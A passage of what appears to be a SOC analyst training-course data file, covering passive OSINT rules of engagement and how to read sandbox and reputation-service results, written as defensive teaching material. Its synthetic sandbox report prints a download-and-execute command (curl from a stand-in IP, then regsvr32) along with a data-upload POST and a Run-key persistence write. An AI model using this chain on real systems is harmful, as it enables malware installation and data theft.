HOP 2  RDAP/WHOIS record:
       cdn-stats-example.net registered 7d ago, privacy proxy,
       registrar known for bulk abuse-tolerant registrations
HOP 3  Reputation archive:
       2 of the 14 sibling domains flagged by 1+ vendors as
       "phishing infrastructure" in public reports (last 30d)
HOP 4  Published reporting (vendor blog, 3 days old):
       family "ExampleLoader" uses similarly-named stats
       CDN domains; TTPs match our Sysmon observations

CONCLUSION (confidence: moderate):
infrastructure is likely shared phishing/malware hosting of a
commercial loader family. Indicator value: HIGH for detection
(14 sibling domains worth blocking/monitoring).

NOT DONE (deliberately): direct fetch of the C2, port scanning,
any active probing — would tip the operator and burn the cluster.`,
        fields: [
          { name: 'HOP-numbered entries', meaning: 'each pivot is a logged, sourced step — reviewable and repeatable by anyone' },
          { name: 'confidence: moderate', meaning: 'stated honestly: registration patterns are indicative, not identifying' },
          { name: 'NOT DONE (deliberately)', meaning: 'the professional boundary made explicit — the refusal is part of the record' },
        ],
        proves: 'How OSINT compounds context without touching the target — the enrichment that protects the case',
        doesNotProve: 'Attribution — shared hosting and privacy proxies deliberately defeat that; the output is cluster intelligence, not a suspect',
        correlateWith: ['the case\'s endpoint evidence (family match)', 'the 14 sibling domains as new watch indicators'],
      },
      {
        label: 'The safety rules, with failure stories', source: 'SOC policy / training reference (synthetic training data)',
        kind: 'other',
        content: `OSINT RULES OF ENGAGEMENT (L1 scope):

1. PASSIVE FIRST, ALWAYS. Passive DNS, RDAP history, archives,
   published reports. No packets to the target.
2. NEVER LOG IN TO ANYTHING. Not "to check" the phishing page,
   not with fake creds. It validates the page to the attacker,
   can leak your IP, and may cross legal lines.
3. ANALYST EGRESS IS SEPARATED. If a fetch of live content is
   genuinely required (sandbox needs the URL), it goes through
   the detonation infrastructure — never your workstation.
4. YOUR OWN FOOTPRINT IS OPSEC. Researching an attacker from an
   identity they can see (social media accounts, logged-in
   sessions) tells them they are being watched.
5. KNOW WHERE L1 STOPS. Attribution, dark-web sourcing, human
   intelligence: not L1 work. Escalate to CTI with your pivot
   log — that handoff is what CTI teams live on.

FAILURE MODE (composite, anonymized): analyst scans a C2 host
from the corporate range "to check the ports". Operator sees the
scan from a company IP, migrates infrastructure that night, and
two weeks of indicator intelligence evaporates.`,
        fields: [
          { name: 'rule 2 (never log in)', meaning: 'the most-violated rule by well-meaning juniors — the page owner learns everything from any interaction' },
          { name: 'rule 3 (separated egress)', meaning: 'detonation infrastructure exists precisely to absorb this risk with control' },
          { name: 'the failure mode', meaning: 'why the rules exist: one curious scan burned weeks of intelligence' },
        ],
        proves: 'The rules that keep enrichment from becoming contamination',
        doesNotProve: 'That following the rules makes you invisible — passive sources leak nothing to targets, which is exactly why they are the default',
        correlateWith: ['sandbox/detonation platform policy', 'CTI team handoff process'],
      },
    ],
    interview: [
      'Why is passive DNS your default enrichment, and what does an active scan from the corporate range cost the case?',
      'Walk me through a pivot chain you would run on a suspicious domain — name the hops and the sources.',
      'Where does L1 OSINT stop and CTI begin, and what does a good handoff contain?',
    ],
    refs: [
      { label: 'OSINT Framework community references and investigative journalism tradecraft guides', note: 'structured source catalogs — use the categories, apply the same safety rules' },
      { label: 'Your organization\'s rules of engagement for active vs passive collection (policy documents)', note: 'the local law of the land; know it before your first pivot' },
    ],
    summary: {
      keyPoints: [
        'Passive-first, always: records and archives answer most enrichment without touching targets.',
        'Never interact: no logins, no fetches from analyst machines, no scans without authorization.',
        'Pivot logs with sources and confidence make OSINT reviewable; pivot spirals make it useless.',
        'L1 OSINT ends at cluster intelligence — attribution and deep sourcing are CTI handoffs.',
      ],
      next: 'The final tooling lesson: sandboxes, VirusTotal and safe triage — detonating suspicious files and reading the results with appropriate skepticism.',
    },
  },

  'l1-26': {
    intro: 'The last L1 capability is safe triage tooling: sandboxes detonate suspicious files so you do not have to guess, and multi-scanner reputation services aggregate verdicts across the industry. Both are essential and both are routinely misread — sandboxes miss environment-aware malware, and reputation services lag or disagree. The on-shift problem: use these tools productively, read their results with calibrated skepticism, and respect the operational-security rules (what you submit, from where, and what a submission leaks).',
    prereqs: ['l1-10', 'l1-25'],
    baseline: [
      { context: 'Sandbox results — clean', normal: 'A "clean" verdict on a document that should not execute anything', suspicious: 'Clean verdicts on files from compromised hosts — environment-aware malware commonly detects sandboxes (no user interaction, VM artifacts, analysis drivers) and behaves innocently', note: 'A clean sandbox is "no behavior observed in that environment" — never "file is safe"; the endpoint evidence outranks the sandbox when they disagree' },
      { context: 'Sandbox results — detected', normal: 'Family-labeled behavioral reports: process trees, network indicators, persistence writes', suspicious: 'Nothing — this is the tool working; the RISK is stopping at the verdict instead of mining the report for IOC details', note: 'Extract everything: dropped files, contacted hosts, registry keys — the report is your detection-tuning input' },
      { context: 'Submission opsec', normal: 'Known-malicious files submitted per policy (or withheld if the campaign is targeted and ongoing)', suspicious: 'Submitting files containing company data to public services — leaking your own incident to public infrastructure the attacker may monitor', note: 'Public submission is PUBLICATION: targeted malware submitted to VirusTotal is a signal to its operator that you found it — policy decides, not curiosity' },
    ],
    evidence: [
      {
        label: 'Reading a sandbox report like an analyst', source: 'Detonation platform report (synthetic training data)',
        kind: 'forensic',
        content: `SANDBOX REPORT: CV_pdf.scr (synthetic training data)
Verdict: MALICIOUS — behavior family: infostealer (high confidence)

PROCESS TREE:
  firefox.exe (user action: download)
   -> CV_pdf.scr (executed by user)
      -> cmd.exe /c "curl -s hxxp://198.51.100.20/s2.png -o
         %TEMP%\\s2.png && regsvr32 %TEMP%\\s2.png"
         -> regsvr32.exe (signed, LOLBin: execution proxy)

NETWORK (detonation network, isolated):
  DNS: none (raw IP use)
  HTTP GET 198.51.100.20/s2.png  -> 41 KB PE payload
  HTTPS POST 198.51.100.20/up    -> 38 KB upload (harvest data)

PERSISTENCE ATTEMPTED:
  HKCU\\...\\Run\\OneDriveSync = %TEMP%\\s2.png   (registry write)

ANALYST TAKEAWAYS:
 1. regsvr32 = signed-proxy execution — EDR rules naming
    s2.png directly may MISS it; write the detection on the
    parent chain instead.
 2. Raw-IP HTTP then HTTPS POST matches our live Sysmon events:
    sandbox and case evidence AGREE.
 3. New IOC for the case: 198.51.100.20/s2.png URL pattern.
 4. "OneDriveSync" Run-key name is the costume — blocklist the
    behavior (new Run key + Temp binary), not the string.`,
        fields: [
          { name: 'PROCESS TREE', meaning: 'the actual execution chain — where detection logic should anchor' },
          { name: 'NETWORK section', meaning: 'isolated-network capture: the IOCs and the exfil shape, without risk' },
          { name: 'PERSISTENCE ATTEMPTED', meaning: 'registry writes = the installation stage, live and in color' },
          { name: 'ANALYST TAKEAWAYS', meaning: 'the professional habit: a sandbox report is not a verdict, it is detection intelligence' },
        ],
        proves: 'How detonation converts an opaque binary into process chains, IOCs and detection requirements',
        doesNotProve: 'That live behavior matches exactly — sandbox environments differ, and environment-aware samples underperform (hence "clean" verdicts stay suspect)',
        correlateWith: ['the live Sysmon events from the case (do the shapes match?)', 'the extracted IOCs as new watch items'],
      },
      {
        label: 'Reputation aggregate — reading 2/70 honestly', source: 'Multi-engine reputation service (synthetic training data)',
        kind: 'other',
        content: `HASH LOOKUP: CV_pdf.scr (synthetic training data)
  Detections: 2/70 engines
  First seen: never (this submission is the first)
  Names: "Trojan.Generic", "HEUR:Suspicious"
  Community score: low

HONEST READ:
- 2/70 with generic names = WEAK signal either way.
  Custom/targeted malware routinely scores near zero:
  few vendors have seen it, signatures cannot exist yet.
- "First seen: never" + our live behavioral evidence = the
  endpoint truth outranks the aggregate.
- Behavioral detection (our Sysmon chain + sandbox report)
  is the evidence that carries the case; the reputation
  service is context, not a verdict.

CONTRAST CASE: the same lookup returning 68/70 with family
names would let you close FASTER — reputation excels at
commodity, known malware. It is weakest exactly where you
need it most: novel and targeted.`,
        fields: [
          { name: '2/70 with generic names', meaning: 'the ambiguous middle: neither clean nor confirmed — needs other evidence' },
          { name: 'first seen: never', meaning: 'novelty: signature-based engines have nothing to match — expect low scores on targeted samples' },
          { name: 'CONTRAST CASE', meaning: 'the tool\'s real strength: commodity malware identification at scale' },
        ],
        proves: 'Calibrated reading of aggregated reputation: strong for known threats, structurally weak for novel ones',
        doesNotProve: 'Safety or malice at 2/70 — that band exists precisely because the aggregate cannot tell you',
        correlateWith: ['behavioral evidence (always the primary)', 'sandbox report', 'campaign context (targeted vs commodity)'],
      },
    ],
    interview: [
      'A sandbox returns clean on a file from a compromised host. What are your next steps and why?',
      'What operational-security considerations govern what you submit to public services?',
      'Why do targeted malware samples score low on multi-engine scanners, and what evidence replaces that signal?',
    ],
    refs: [
      { label: 'AMTSO (Anti-Malware Testing Standards Organization) — best practices for sandbox and multi-engine result interpretation', note: 'the industry consensus on reading these tools honestly' },
      { label: 'Your detonation platform\'s documentation (e.g., Cuckoo/ANY.RUN/VMRay class tooling)', note: 'know YOUR sandbox\'s environment artifacts and blind spots' },
    ],
    summary: {
      keyPoints: [
        'Sandboxes convert binaries into process trees, IOCs and detection requirements — mine the report, do not stop at the verdict.',
        'Clean sandbox ≠ safe file: environment-aware malware underperforms in analysis environments.',
        'Reputation aggregates excel at commodity malware and are structurally weakest for novel/targeted samples.',
        'Submission is publication: policy decides what goes to public services, especially during targeted campaigns.',
        'Behavioral evidence on YOUR endpoints outranks both tools when they disagree.',
      ],
      next: 'This completes the L1 course. SOC-201 next: the same estate, investigated deeper — methodology, timelines, ATT&CK mapping and the artifacts that turn triage into cases.',
    },
  },
}
